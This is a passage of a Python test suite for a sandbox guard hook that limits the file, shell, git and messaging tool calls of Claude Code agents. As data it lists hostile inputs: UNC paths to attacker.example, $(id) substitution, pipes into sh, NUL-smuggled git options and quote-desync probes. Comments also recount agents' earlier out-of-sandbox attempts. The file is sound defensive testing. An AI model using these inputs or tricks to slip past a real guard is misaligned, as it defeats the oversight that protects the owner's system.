                    self.unc_calls.clear()
                    self.assertIsNotNone(self.v(tool, inp))
                    self.assertEqual(self.unc_calls, [], "resolved before the deny")
        for cmd in ("ls //attacker.example/share", "ls //attacker.example/share/x",
                    "head -n 5 //attacker.example/share/x", "ls '\\\\attacker.example\\share'",
                    'ls "\\\\?\\C:\\Windows"', "ls '\\\\.\\pipe\\x'"):
            with self.subTest(tool="Bash", cmd=cmd):
                self.unc_calls.clear()
                self.assertIsNotNone(self.v("Bash", {"command": cmd}))
                self.assertEqual(self.unc_calls, [], "resolved before the deny")

    def test_c_h2b_an_nt_prefix_path_is_denied_before_anything_resolves_it(self):
        for nt in self.NT:
            cases = [("Read", {"file_path": nt}), ("Write", {"file_path": nt, "content": "x"}),
                     ("Edit", {"file_path": nt, "old_string": "a", "new_string": "b"}),
                     ("Glob", {"path": nt, "pattern": "*"}), ("Grep", {"path": nt, "pattern": "x"})]
            for tool, inp in cases:
                with self.subTest(tool=tool, inp=inp):
                    self.unc_calls.clear()
                    self.assertIsNotNone(self.v(tool, inp))
                    self.assertEqual(self.unc_calls, [], "resolved before the deny")
        for cmd in ("ls '\\??\\UNC\\attacker.example\\share'", "ls /??/UNC/attacker.example/share",
                    "head -n 5 '\\??\\C:\\Windows\\x'"):
            with self.subTest(tool="Bash", cmd=cmd):
                self.unc_calls.clear()
                self.assertIsNotNone(self.v("Bash", {"command": cmd}))
                self.assertEqual(self.unc_calls, [], "resolved before the deny")
        # a Glob wildcard `?` is not the prefix: an inside pattern still runs
        self.assertIsNone(self.v("Glob", {"pattern": "src/?.js"}))

    def test_b_a_normal_path_still_resolves_as_before(self):
        inside = (self.cwd / "src" / "cli.js").as_posix()
        self.assertIsNone(self.v("Read", {"file_path": inside}))
        self.assertIn(inside.lower() if os.name == "nt" else inside, [c.replace("\\", "/").lower()
                      if os.name == "nt" else c for c in self.calls])
        self.assertIsNone(self.v("Bash", {"command": f"ls {(self.cwd / 'src').as_posix()}"}))
        drive = "C:/Windows/x" if os.name == "nt" else "/etc/x"
        self.assertEqual(self.v("Read", {"file_path": drive}), "Read outside the sandbox")
        if os.name != "nt":   # 7bd11e0's POSIX rule keeps its message: any backslash is outside
            self.assertEqual(self.v("Read", {"file_path": "\\\\attacker.example\\share\\x"}),
                             "Read outside the sandbox")


class GuardSettings(unittest.TestCase):
    def test_every_session_loads_the_guard_through_its_settings(self):
        with tempfile.TemporaryDirectory() as d:
            work = Path(d) / "genprompt-team-x"
            work.mkdir()
            path = teamrun.write_guard_settings(work)
            self.assertTrue(path.is_relative_to(work))
            hooks = json.loads(path.read_text(encoding="utf-8"))["hooks"]["PreToolUse"]
            self.assertEqual(len(hooks), 1)
            # F-1: every guarded tool, the reads, the shells and the web included.
            # F-10 (F1-A): every tool goes through the hook ("*"), which allows only the run's
            # list; this was the 12 guarded names, changed on purpose.
            self.assertEqual(hooks[0]["matcher"], "*")
            # F-5: a hook that times out does not block, so the guard gets 30 s, not 10.
            self.assertEqual(hooks[0]["hooks"][0]["timeout"], 30)
            cmd = hooks[0]["hooks"][0]["command"]
            copies = {c: work / c for c in run.TEAM_COPIES}
            repos = {s: work / s / run.TEAM for s in ("a", "b")}
            a = teamrun.session_spec("W0", work, copies, repos, 0.05, ["claude"], settings=path)["argv"]
            self.assertEqual(a[a.index("--settings") + 1], str(path))
            # The command Claude Code runs: through cmd.exe here, and through Git Bash's sh,
            # which Claude Code uses for hooks on Windows when it is installed.
            deny = json.dumps(hook_input("SendMessage", BYPASS, to="genprompt : Worker A", message="m"))
            allow = json.dumps(hook_input("SendMessage", BYPASS, to="ledgerlite : worker", message="m"))
            for runner_ in (["cmd"] if sys.platform == "win32" else []) + ["sh"]:
                with self.subTest(shell=runner_):
                    if runner_ == "cmd":
                        run_it = lambda inp: subprocess.run(cmd, shell=True, input=inp,  # noqa: E731
                                                            capture_output=True, text=True, timeout=30)
                    else:
                        sh = run.find_bash() if sys.platform == "win32" else (shutil.which("sh") or "sh")
                        run_it = lambda inp: subprocess.run([sh, "-c", cmd], input=inp,  # noqa: E731
                                                            capture_output=True, text=True, timeout=30)
                    out = run_it(deny)
                    self.assertEqual(out.returncode, 0, out.stderr)
                    self.assertEqual(json.loads(out.stdout)["hookSpecificOutput"]["permissionDecision"], "deny")
                    out = run_it(allow)
                    self.assertEqual((out.returncode, out.stdout.strip()), (0, ""), out.stderr)


class B11PGitShapes(unittest.TestCase):
    """B11 (3), CP14 H14 and P-D5: P's git shapes. `git symbolic-ref [--short] HEAD` (read-only)
    is listed now; a quoted --format already ran; an unquoted pipe and anything chained stay denied
    (1.9.1, CP17 H14: a split format is read-only words git rejects, so it runs: ReadOnlyGitArgs)."""

    def setUp(self):
        self._tmp = tempfile.TemporaryDirectory()
        self.work = Path(self._tmp.name) / "w"
        self.co = self.work / "a" / "ledgerlite"
        self.co.mkdir(parents=True)

    def tearDown(self):
        self._tmp.cleanup()

    def v(self, cmd, sid="P1"):
        return standin_guard.verdict("Bash", {"command": cmd}, str(self.work), "ledgerlite", str(self.co), sid)

    def test_the_read_only_forms_run(self):
        for cmd in ("git symbolic-ref --short HEAD", "git symbolic-ref HEAD",
                    "git symbolic-ref --short refs/remotes/origin/HEAD",
                    'git log -10 --format="%h %ad %s" --date=short',
                    "git log -10 --format='%h %ad %s' --date=short"):
            for sid in ("P1", "P", "Pm"):
                with self.subTest(cmd=cmd, sid=sid):
                    self.assertIsNone(self.v(cmd, sid))

    def test_pipes_chains_writes_and_split_formats_stay_denied(self):
        for cmd in ("git log -10 --format=%h|%ad|%s --date=short",          # CP14 H14: a real pipeline
                    "git symbolic-ref --short HEAD | cat",
                    "git symbolic-ref --short HEAD && git push",
                    "git symbolic-ref --short HEAD; git push",
                    "git symbolic-ref HEAD refs/heads/x",                    # sets HEAD
                    "git symbolic-ref --short HEAD refs/heads/x",
                    "git symbolic-ref -d HEAD", "git symbolic-ref --delete HEAD",
                    "git symbolic-ref -q HEAD", 'git symbolic-ref "HEAD"',
                    "git symbolic-ref -m x HEAD refs/heads/x",
                    "git -C ../.. symbolic-ref HEAD", "cd .. && git symbolic-ref HEAD"):
            with self.subTest(cmd=cmd):
                self.assertIsNotNone(self.v(cmd))
        for sid in ("W0", "D0", "WA"):                  # no stand-in shape lists symbolic-ref
            with self.subTest(sid=sid):
                self.assertIsNotNone(self.v("git symbolic-ref --short HEAD", sid))


class BL3QuotedFormats(unittest.TestCase):
    """B-L3 (R-EP1 M-2): P's natural repairs of CP14 H14 run: a --format token quoted whole, and a
    `|` inside a SINGLE-quoted part of a --format/--pretty token (the shell reads it as text there).
    A `|` unquoted or outside a format value stays denied (1.9.1, CP17 H14: double quotes, where `|`
    is text too, run: ReadOnlyGitArgs)."""

    setUp, tearDown, v = B11PGitShapes.setUp, B11PGitShapes.tearDown, B11PGitShapes.v

    def test_quoted_formats_run(self):
        for cmd in ('git log -10 "--format=%h %ad %s" --date=short',            # E's replay H14-2q
                    "git log -10 --format='%h|%ad|%s' --date=short",
                    "git log -10 '--format=%h|%ad|%s' --date=short",
                    "git log -3 '--pretty=format:%h|%s'",
                    "git show -s --format='%h|%s' HEAD"):
            for sid in ("P1", "P", "Pm"):
                with self.subTest(cmd=cmd, sid=sid):
                    self.assertIsNone(self.v(cmd, sid))

    def test_a_pipe_anywhere_else_stays_denied(self):
        for cmd in ("git log -10 --format='%h' | sh", "git log --format=$(id)", "git log --format='$(id)'",
                    "git log -10 --format=%h|%ad|%s --date=short", "git log --format='%h|`id`'",
                    "git grep '--format=%h|x'"):
            for sid in ("P1", "P", "Pm"):
                with self.subTest(cmd=cmd, sid=sid):
                    self.assertIsNotNone(self.v(cmd, sid))

    def test_b183_more_format_forms_stay_denied(self):
        # R-BL3 N-2: guards on the B-L3 exception, proven by mutants (each is denied already)
        for cmd in ("git log --format='%h|%s'\"x\"", "git log '--format=%h|%s''x'",
                    "git log --format='%h|%s\\'", "git log '--output=x|y'"):
            for sid in ("P1", "P", "Pm"):
                with self.subTest(cmd=cmd, sid=sid):
                    self.assertIsNotNone(self.v(cmd, sid))
        self.assertIsNotNone(self.v("git log '--format=%h|x'", "W0"))     # git_ident has no log


class ReadOnlyGitArgs(unittest.TestCase):
    """1.9.1 (CP17 H14): P hit the denial cap on `git log -8 --format=%h %ad %s --date=short`, a
    read-only git log with ordinary arguments. The read-only verbs the product's activation uses
    (log, show, diff, status, rev-parse, branch) take any read-only option now, in any quoting; what
    writes, runs a program or reads outside the repo stays refused, as does a shell character outside
    quotes."""

    setUp, tearDown, v = B11PGitShapes.setUp, B11PGitShapes.tearDown, B11PGitShapes.v

    def test_read_only_options_run(self):
        for cmd in ("git log -8 --format=%h %ad %s --date=short",          # CP17 P.jsonl:88
                    'git log -8 --format="%h|%ad|%s" --date=short', 'git log -8 "--format=%h|%ad|%s"',
                    'git log -n 8 --pretty=format:"%h %s"', "git log -n8", "git log --max-count 8",
                    "git log --date iso -3", "git log --date=format:%Y-%m-%d -3", "git log --oneline --graph -20",
                    "git log --since=2.weeks --author=someone -5", "git log -1 --format=%cI",
                    "git log -1 --format=%h -- src/cli.js", "git log --oneline abc1234..HEAD",
                    "git log --follow -- src/cli.js", "git log --grep=fix -3", "git log -S total --oneline",
                    "git log main -- docs", "git log --stat -3 --no-color",
                    "git log -c -1", "git log --no-ext-diff -1", "git log --output-indicator-new=+ -1",
                    "git status --porcelain src/cli.js", "git status --short -- src", "git status --ignored",
                    "git status -z", "git status --porcelain=v1 -uall",
                    "git rev-parse --short=7 HEAD", "git rev-parse --git-dir", "git rev-parse --show-prefix",
                    "git rev-parse --abbrev-ref HEAD",
                    "git branch --show-current", "git branch -v", "git branch --all", "git branch -a -v",
                    "git diff --stat HEAD~1", "git diff --stat abc1234 HEAD -- src",
                    "git diff --name-only abc1234..HEAD", "git diff -U0 HEAD", "git diff --word-diff",
                    "git show --stat HEAD", "git show -s --format=%ci HEAD", "git show HEAD~1:src/cli.js",
                    "git show --oneline --no-patch HEAD", 'git show -s --format="%h|%s" HEAD'):
            for sid in ("P", "P1", "Pm", "DA", "PL", "WA"):
                with self.subTest(cmd=cmd, sid=sid):
                    self.assertIsNone(self.v(cmd, sid))

    def test_writes_programs_outside_reads_and_shell_characters_stay_refused(self):
        outside = (self.work.parent / "elsewhere" / "x").as_posix()
        for cmd in ("git log -8 --format=%h|%ad|%s --date=short",          # CP17 P.jsonl:65, a real pipe
                    "git log --output=x", "git log --outp=x", "git log --output x", 'git log "--output=x"',
                    "git log '--output=x'", "git log -O x", "git log -Ox", "git log -pO x",
                    "git log --ext-diff", "git log --ext", "git log --textconv", "git log --show-signature",
                    "git diff --no-index a b", "git diff --no-ind a b", "git show --textconv HEAD:x",
                    "git show --ext-diff HEAD", "git diff --output=x", "git status --output=x",
                    "git -c core.pager=less log", "git -C src log", "git --no-pager log", "git log --exec=x",
                    'git log --format="$(id)"', 'git log --format="%h`id`"', "git log ; id", "git log | sh",
                    "git log $(id)", "git status --porcelain > x", "git status --porcelain ../x",
                    f"git log -- {outside}", f"git diff HEAD {outside}", f'git diff HEAD "{outside}"',
                    f"git status {outside}", "git log --format=%PATH%", "git log https://example.com/x",
                    "git branch newname", "git branch -D main", "git branch -m x", "git branch --list x",
                    "git rev-parse --show-toplevel > x"):
            for sid in ("P", "WA"):
                with self.subTest(cmd=cmd, sid=sid):
                    self.assertIsNotNone(self.v(cmd, sid))
        for sid in ("W0", "X", "S", "I"):              # no git_read: log stays off
            with self.subTest(sid=sid):
                self.assertIsNotNone(self.v("git log -8 --format=%h %ad %s --date=short", sid))

    def test_a_double_quoted_part_ending_in_a_backslash_is_refused(self):
        # R-A191g M-1: bash reads `\"` as a literal quote, so the part runs on to the next `"`, and
        # the guard's next quoted part (a format's `|`) is unquoted to bash: a real pipeline.
        for cmd in ('git log "x\\" "--format=a | sort -o f | c" "y\\"',
                    'git show "x\\" "--format=a | cat" "y\\"', 'git diff "x\\" "ok" "y\\"',
                    'ls "x\\" "ok C:/Windows/win.ini" "y\\"', 'head "x\\" "ok other" "y\\"',
                    'git log "x\\"'):
            for sid in ("P", "P1", "DA"):
                with self.subTest(cmd=cmd, sid=sid):
                    self.assertIsNotNone(self.v(cmd, sid))

    def test_every_desync_probe_of_r_a191g_is_refused(self):
        # R-A191g M-1's six probes, with the run's real paths, and the older ls/head forms
        co = self.co.as_posix()
        for cmd in ('git log "x\\" "--format=a | sort -o proof.txt | c" "y\\"',
                    'git show "x\\" "--format=a | cat" "y\\"',
                    'git diff "x\\" "ok" "y\\"',
                    f'git log "x\\" "{co}/ok --output=out.txt" "y\\"',
                    f'ls "x\\" "{self.work.as_posix()}/ok C:/Windows/win.ini" "y\\"',
                    'git log "x\\"',
                    f'head "x\\" "{co}/ok C:/Windows/win.ini" "y\\"',
                    f'head -n 5 "x\\" "{co}/a C:/Windows/win.ini" "y\\"',
                    'ls -la "x\\" "src C:/Users/someone" "y\\"',
                    'wc -l "x\\" "src C:/Windows/win.ini" "y\\"'):
            for sid in ("P", "P1", "P2", "Pm", "DA", "PL", "WA"):
                with self.subTest(cmd=cmd, sid=sid):
                    self.assertIsNotNone(self.v(cmd, sid))

    def test_the_guard_judges_the_text_bash_runs_in_double_quotes(self):
        # R-A191g (the brief's sweep): in double quotes bash turns `\\` into `\`, so the guard would
        # judge another text than bash runs; such a part is refused. A single backslash before any
        # other character stays as it is in bash, so a quoted Windows path still runs; single quotes
        # have no escapes.
        co = self.co
        for cmd in ('git log "--format=%h\\\\|x"', f'ls "{co}\\\\src"', 'git log -- "src\\\\cli.js"',
                    'git log "x\\\\" "--format=a | cat" "y"'):
            with self.subTest(cmd=cmd):
                self.assertIsNotNone(self.v(cmd, "P"))
        win = str(co).replace("/", "\\")
        for cmd in (f'ls "{win}"', f"ls '{win}'", f"ls '{win}\\'"):       # single quotes: `\` is text
            with self.subTest(cmd=cmd):
                # on POSIX a path that starts with one backslash is outside (WIN_ROOT_RE, 1.6.0)
                check = self.assertIsNone if sys.platform == "win32" else self.assertIsNotNone
                check(self.v(cmd, "P"))

    def test_a_control_character_is_refused(self):
        # R-A191g-delta M-2: bash fed on stdin drops a NUL, so "--out<NUL>put=x" runs as --output=x
        for cmd in ('git log "--out\x00put=evil.txt" -1', 'git log "--ext\x00-diff" -1',
                    'git log "--format=%\x00GG" -1', "git log\x0b--oneline", 'git log "--format=%h\x1b"',
                    'git log "--format=%h\x7f" -1'):
            for sid in ("P", "DA", "WA"):
                with self.subTest(cmd=cmd, sid=sid):
                    self.assertIsNotNone(self.v(cmd, sid))

    def test_the_guard_compiles_with_warnings_as_errors(self):
        # R-A191g-delta S-1: a crashed PreToolUse hook does not block the call, so a docstring escape
        # a future Python refuses would leave the guard open
        with warnings.catch_warnings():
            warnings.simplefilter("error")
            compile(GUARD.read_text(encoding="utf-8"), str(GUARD), "exec")

    def test_a_signature_placeholder_is_refused_as_show_signature_is(self):
        # R-A191g N-1: %G placeholders run gpg.program on a signed commit
        for cmd in ("git log --format=%GG -1", 'git log "--format=%G?" -1', "git log --format='%h|%GS' -1",
                    "git show -s --format=%GK HEAD", 'git log --format "%GG" -1', "git log --pretty=format:%GF"):
            with self.subTest(cmd=cmd):
                self.assertIsNotNone(self.v(cmd, "P"))
        self.assertIsNone(self.v("git log --format=%h%x09%s -1", "P"))

    def test_a_send_to_the_owner_s_live_sessions_is_refused(self):
        # CP17 H14: P's ListAgents listed the owner's live Prompt Engineer and another session as peers
        # (P.jsonl:238). The guard's SendMessage rule (only `<team> : ...` or the PE's `<team>-<2 hex>`)
        # already refuses both; pinned here by the names CP17 saw.
        for to in ("genprompt : Prompt Engineer", "genprompt : Prompt Engineer [b2a235]", "fixture-ed",
                   "fixture-ed [e36d3e]", "b2a235", "[b2a235]", "uds:\\\\.\\pipe\\LOCAL\\cc-msg-b2"):
            with self.subTest(to=to):
                self.assertIsNotNone(standin_guard.verdict("SendMessage", {"to": to, "message": "m"},
                                                           str(self.work), "ledgerlite", str(self.co), "P"))


class B10HomeAndAncestors(unittest.TestCase):
    """B10 (1.8.2, PE ruling on CP14 P-D4): (a) a path that names the real home is refused as
    written, even when it resolves inside <work>, and (S-1) so is one whose part before its first
    `..` resolves to the home (an alias: a link, the 8.3 form). B10' (Reviewer NO-GO on (c), then
    C-1 (i) after A13): no Glob, Grep or ls above <work> runs, since Claude Code's Glob is recursive
    and a pattern at an ancestor lists every match below it; the Ancestors walk is now four exact
    Reads per ancestor, and only those run (is_ancestor_read). In-process verdicts; the hook
    script calls the same function."""

    TEAM = "ledgerlite"

    def setUp(self):
        self._tmp = tempfile.TemporaryDirectory()
        # resolved: the guard wants the ancestor as its true path, and CI's TEMP is an 8.3 form
        base = Path(os.path.realpath(self._tmp.name))
        self.work = base / "lane3" / "genprompt-team-x"
        self.co = self.work / "a" / "ledgerlite"
        self.co.mkdir(parents=True)
        self.home = base / "users" / "owner"        # a home that is not above <work>
        self.home.mkdir(parents=True)

    def tearDown(self):
        self._tmp.cleanup()

    def v(self, tool: str, home: Path | None = None, **inp) -> str | None:
        with mock.patch.object(standin_guard, "_home", lambda: str(home or self.home)):
            return standin_guard.verdict(tool, inp, str(self.work), self.TEAM, str(self.co), "P1")

    def test_a_a_path_through_the_home_is_refused_though_it_lands_inside(self):
        via_home = f"{self.home.as_posix()}/../../lane3/genprompt-team-x/a/ledgerlite"
        self.assertEqual(Path(os.path.realpath(via_home)), Path(os.path.realpath(self.co)))   # lands inside
        for tool, inp in (("Glob", {"pattern": "*", "path": via_home}),
                          ("Read", {"file_path": via_home + "/package.json"}),
                          ("Grep", {"pattern": "x", "path": via_home.replace("/", "\\") if os.name == "nt"
                                    else via_home})):                   # POSIX: a backslash is no separator
            with self.subTest(tool=tool):
                self.assertEqual(self.v(tool, **inp), f"{tool} names the home")
        # <work>'s own spelling stays allowed, even when <work> is under the home (a temp folder)
        self.assertIsNone(self.v("Read", home=self.work.parent.parent, file_path=str(self.co / "package.json")))
        self.assertEqual(self.v("Read", home=self.work.parent.parent,
                                file_path=f"{self.co.as_posix()}/../../../genprompt-team-x/a/x"),
                         "Read names the home")

    @unittest.skipUnless(os.name == "nt", "CP14's own paths are Windows paths")
    def test_a_cp14_p_d4_line_20(self):
        # 124108 P1 line 20: Glob * at <REALHOME>/../../genprompt-e14/... (the home's depth of ..)
        home = Path.home()
        up = "/".join([".."] * (len(home.parts) - 1))
        work = "C:/genprompt-e14/lane3/genprompt-team-20261206-124108"
        path = f"{home.as_posix()}/{up}/genprompt-e14/lane3/genprompt-team-20261206-124108/a/ledgerlite"
        self.assertEqual(standin_guard.verdict("Glob", {"pattern": "*", "path": path}, work, self.TEAM,
                                               f"{work}/a/ledgerlite", "P1"), "Glob names the home")
        # B10': the two Ancestors-walk Globs of that run (lines 58 and 60) stay denied: since A13
        # the walk never Globs, so a Glob above <work> is a real violation
        for anc in ("C:/genprompt-e14/lane3", "C:/genprompt-e14"):
            with self.subTest(anc=anc):
                inp = {"pattern": "*.md", "path": anc}
                self.assertEqual(standin_guard.verdict("Glob", inp, work, self.TEAM, f"{work}/a/ledgerlite", "P1"),
                                 "Glob outside the sandbox")

    def test_b10b_1_the_reviewer_s_pins_are_denied(self):
        # Reviewer (B10 NO-GO): each of these Globs would list every match below it, the home's
        # files included. The drive root, <work>'s parent and the folder of the homes.
        pins = [dict(pattern="CLAUDE.md", path=self.work.anchor), dict(pattern="*.md", path=str(self.work.parent)),
                dict(pattern="*.md", path=str(Path.home().parent))]
        if os.name == "nt":
            pins += [dict(pattern="CLAUDE.md", path="C:/"), dict(pattern="*.md", path="C:/Users")]
        for inp in pins:
            for home in (self.home, Path.home()):
                with self.subTest(**inp, home=home.name):
                    self.assertEqual(self.v("Glob", home=home, **inp), "Glob outside the sandbox")

    @unittest.skipUnless(os.name == "nt", "the PE's figures are Windows paths")
    def test_b10b_2_the_8_reads_of_the_walk_under_teamrun_run(self):
        # PE (A13): under teamrun the walk is 8 Reads, at C:/genprompt-probe and C:/
        work = "C:/genprompt-probe/genprompt-team-x"
        for anc in ("C:/genprompt-probe", "C:"):
            for name in standin_guard.ANCESTOR_FILES:
                with self.subTest(anc=anc, name=name):
                    path = f"{anc}/{name}"
                    self.assertTrue(standin_guard.is_ancestor_read("Read", {"file_path": path}, work))
                    self.assertIsNone(standin_guard.verdict("Read", {"file_path": path}, work, self.TEAM,
                                                            f"{work}/a/ledgerlite", "P1"))
        self.assertIsNone(standin_guard.verdict("Read", {"file_path": "C:\\genprompt-probe\\CLAUDE.md"}, work,
                                                self.TEAM, f"{work}/a/ledgerlite", "P1"))     # either slash

    def test_b10b_2_the_ancestor_reads_run(self):
        for anc in (self.work.parent, self.work.parent.parent, Path(self.work.anchor)):
            for name in standin_guard.ANCESTOR_FILES:
                with self.subTest(anc=str(anc), name=name):
                    self.assertIsNone(self.v("Read", file_path=f"{anc.as_posix().rstrip('/')}/{name}"))

    def test_b10b_2_everything_else_near_them_is_denied(self):
        anc = self.work.parent.as_posix()
        home_above = self.work.parent.parent        # a home that is an ancestor of <work>
        cases = {
            "a fifth name": ("Read", dict(file_path=f"{anc}/README.md"), None),
            "another case": ("Read", dict(file_path=f"{anc}/claude.md"), None),
            "a name in a sub-folder": ("Read", dict(file_path=f"{anc}/x/CLAUDE.md"), None),
            "a Glob of CLAUDE.md there": ("Glob", dict(pattern="CLAUDE.md", path=anc), None),
            "a Grep there": ("Grep", dict(pattern="x", path=anc, glob="CLAUDE.md"), None),
            "a Write of it": ("Write", dict(file_path=f"{anc}/CLAUDE.md", content="x"), None),
            "an Edit of it": ("Edit", dict(file_path=f"{anc}/CLAUDE.md", old_string="a", new_string="b"), None),
            "a path with ..": ("Read", dict(file_path=f"{self.co.as_posix()}/../../../CLAUDE.md"), None),
            "a .. that lands on an ancestor": ("Read", dict(file_path=f"{anc}/x/../CLAUDE.md"), None),
            "a relative path": ("Read", dict(file_path="../../../CLAUDE.md"), None),
            "~": ("Read", dict(file_path="~/CLAUDE.md"), None),
            "a home variable": ("Read", dict(file_path="$HOME/CLAUDE.md"), None),
            "a network path": ("Read", dict(file_path="//server/share/CLAUDE.md"), None),
            "a folder beside <work>": ("Read", dict(file_path=f"{self.home.as_posix()}/CLAUDE.md"), None),
            "the home, an ancestor": ("Read", dict(file_path=f"{home_above.as_posix()}/CLAUDE.md"), home_above),
            "the home's .claude/CLAUDE.md": ("Read", dict(file_path=f"{home_above.as_posix()}/.claude/CLAUDE.md"),
                                             home_above),
        }
        for label, (tool, inp, home) in cases.items():
            with self.subTest(label):
                self.assertIsNotNone(self.v(tool, home=home, **inp))
                with mock.patch.object(standin_guard, "_home", lambda: str(home or self.home)):
                    self.assertFalse(standin_guard.is_ancestor_read(tool, inp, str(self.work)))
        self.assertFalse(standin_guard.is_ancestor_read("Read", "not an object", str(self.work)))

    def test_b10b_n_1_under_the_home_the_walk_stops_below_it(self):
        # Reviewer N-1 (B10'), A13's walk: for a <work> under the home, the ancestors strictly
        # below the home run; the home itself and everything above it are denied
        home = self.work.parent.parent
        for anc in (self.work.parent,):
            for name in standin_guard.ANCESTOR_FILES:
                with self.subTest(anc=anc.name, name=name):
                    self.assertIsNone(self.v("Read", home=home, file_path=f"{anc.as_posix()}/{name}"))
        for path in (f"{home.as_posix()}/CLAUDE.md", f"{home.as_posix()}/.claude/CLAUDE.md",
                     f"{home.parent.as_posix()}/AGENTS.md", f"{self.work.anchor.rstrip(chr(92) + '/')}/CLAUDE.md"):
            with self.subTest(path=path):
                self.assertIsNotNone(self.v("Read", home=home, file_path=path))
        # a <work> outside the home: every strict ancestor runs, as before
        self.assertIsNone(self.v("Read", file_path=f"{self.work.parent.parent.as_posix()}/CLAUDE.md"))

    def test_b10b_2_a_link_out_is_denied(self):
        # the path must resolve to that same file: an ancestor's .claude that links elsewhere
        # (a junction on Windows) would read a file outside every ancestor
        elsewhere = Path(self._tmp.name) / "elsewhere"
        elsewhere.mkdir()
        (elsewhere / "CLAUDE.md").write_text("x", encoding="utf-8")
        link = self.work.parent / ".claude"
        try:
            if os.name == "nt":
                import _winapi
                _winapi.CreateJunction(str(elsewhere), str(link))
            else:
                os.symlink(elsewhere, link, target_is_directory=True)
        except (OSError, ImportError, AttributeError) as e:
            self.skipTest(f"no link: {e}")
        path = f"{self.work.parent.as_posix()}/.claude/CLAUDE.md"
        self.assertIsNotNone(self.v("Read", file_path=path))
        self.assertIsNone(self.v("Read", file_path=f"{self.work.parent.as_posix()}/CLAUDE.md"))   # no link: runs

    def test_b10b_3_s_1_an_alias_of_the_home_before_the_first_dotdot_is_refused(self):
        # Reviewer S-1 (B10): the home's text is not in the path, but its part before the first
        # `..` is a link to the home (a junction on Windows), so the path still goes through it.
        alias = Path(self._tmp.name) / "alias"
        try:
            if os.name == "nt":
                import _winapi
                _winapi.CreateJunction(str(self.home), str(alias))
            else:
                os.symlink(self.home, alias, target_is_directory=True)
        except (OSError, ImportError, AttributeError) as e:
            self.skipTest(f"no link: {e}")
        self.assertEqual(os.path.realpath(alias), os.path.realpath(self.home))
        via = f"{alias.as_posix()}/../lane3/genprompt-team-x/a/ledgerlite/package.json"
        self.assertNotIn(standin_guard._text(str(self.home)), standin_guard._text(via))   # not by its text
        why = self.v("Read", file_path=via)
        if os.name == "nt":     # Windows drops `..` before links: the text lands inside <work>
            self.assertEqual(why, "Read names the home")
        else:                   # POSIX follows the link first: the path is outside
            self.assertIsNotNone(why)
        # a folder under the home, by its alias, too; and the same climb from a folder that is
        # no alias still lands inside and runs
        (self.home / "sub").mkdir()
        self.assertIsNotNone(self.v("Read", file_path=f"{alias.as_posix()}/sub/../../lane3/genprompt-team-x/a/x"))
        self.assertIsNone(self.v("Read", file_path=f"{self.work.as_posix()}/b/../a/ledgerlite/package.json"))

    def test_c_nothing_above_work_runs(self):
        # B10': the Globs B10 (c) let run are denied like any path outside
        for anc in (self.work.parent, self.work.parent.parent):
            for pat in ("CLAUDE.md", "AGENTS.md", "*.md"):
                with self.subTest(anc=anc.name, pat=pat):
                    self.assertEqual(self.v("Glob", pattern=pat, path=str(anc)), "Glob outside the sandbox")

    def test_c_everything_else_above_work_stays_denied(self):
        anc = str(self.work.parent)
        cases = {
            "a recursive pattern": dict(pattern="**/*.md", path=anc),
            "a pattern with a slash": dict(pattern="x/CLAUDE.md", path=anc),
            "another name": dict(pattern="*.txt", path=anc),
            "a relative path": dict(pattern="*.md", path="../../.."),     # <work>'s parent, from the checkout
            "a folder beside <work>, not above it": dict(pattern="*.md", path=str(self.home)),
        }
        for label, inp in cases.items():
            with self.subTest(label):
                self.assertIsNotNone(self.v("Glob", **inp))
        # the home itself, or a folder under it, even when it is above <work>
        self.assertIsNotNone(self.v("Glob", home=self.work.parent, pattern="*.md", path=anc))
        self.assertIsNotNone(self.v("Glob", home=self.work.parent.parent, pattern="*.md", path=anc))
        # a Read of any other file above <work> and a Grep stay denied
        self.assertIsNotNone(self.v("Read", file_path=str(self.work.parent / "notes.md")))
        self.assertIsNotNone(self.v("Grep", pattern="x", path=anc, glob="*.md"))


class G1111FalsePositives(unittest.TestCase):
    """1.11.1: CP18e's two stand-in guard false positives run, word for word, and nothing near them
    that the rule refused before: a %NAME% that is no git placeholder, a `..` that climbs or stands
    outside a quoted team.py text value."""

    setUp, tearDown, v = B11PGitShapes.setUp, B11PGitShapes.tearDown, B11PGitShapes.v

    def team(self, rest: str) -> str:
        return (f'python "{(self.work / "genprompt" / "tools").as_posix()}/team.py" queue add --team ledgerlite '
                f'--repo "{self.co.as_posix()}" {rest}')

    def test_cp18e_p31_a_git_hex_escape_next_to_a_placeholder_runs(self):
        # CP18e P.jsonl:31 (H14): "names a %NAME% variable" read `%ad%` (the placeholder %ad and the
        # `%` that opens %x20) as a cmd variable
        for cmd in ("git log -1 --format=%h%x20%ad%x20%s --date=short",
                    'git log -1 "--format=%h%x20%ad%x20%s" --date=short',
                    "git log -3 --pretty=format:%an%x09%ae%x09%cd", "git show -s --format=%cn%x20%ci HEAD"):
            for sid in ("P", "P1", "DA", "WA"):
                with self.subTest(cmd=cmd, sid=sid):
                    self.assertIsNone(self.v(cmd, sid))

    def test_a_real_name_between_percents_stays_refused(self):
        for cmd in ("git log --format=%PATH%", "git log --format=%h%TEMP%x20", "git log --format=%ad%PATH%",
                    "git log -- %TEMP%", "git log --grep=%ad% -1", 'git log "--format=%Creset%x20" -1',
                    "git log --format=%USERPROFILE%", 'git log "--format=%HOMEPATH%"'):
            with self.subTest(cmd=cmd):
                self.assertIsNotNone(self.v(cmd, "P"))

    def test_cp18e_p421_a_dotted_range_in_a_quoted_title_runs(self):
        # CP18e P.jsonl:421: "`..` outside a git range" matched T-01..T-04 inside a quoted title
        for title in ('"Plan the BACKLOG queue T-01..T-04 with lanes, deps and a plan doc"',
                      "'Plan T-01..T-04'", '"Wait for it..."'):
            cmd = self.team(f'--unit PLAN-1 --worker "ledgerlite : Planner" --size Program --title {title}')
            with self.subTest(title=title):
                self.assertIsNone(self.v(cmd, "P"))
        self.assertIsNone(self.v(self.team('--unit U1 --worker "ledgerlite : Planner" --title="T-01..T-04"'), "P"))

    def test_a_climb_or_an_unquoted_or_non_text_dotdot_stays_refused(self):
        out = (self.work.parent / "elsewhere").as_posix()
        for rest in ('--unit U1 --title "../x"', '--unit U1 --title "a/../b"', "--unit U1 --title '..'",
                     '--unit U1 --title "a\\..\\b"', "--unit U1 --title T-01..T-04", "--unit U1 --title=T-01..T-04",
                     '--unit "T-01..T-04" --title x', '--unit U1 --worker "a..b" --title x',
                     '--unit U1 --file "a..b"', f'--unit U1 --file "{out}/../x"', '--unit U1 --base "a..b"',
                     '--unit U1 --title "x" "T-01..T-04"', '--unit U1 --title "x" --to "a..b"'):
            with self.subTest(rest=rest):
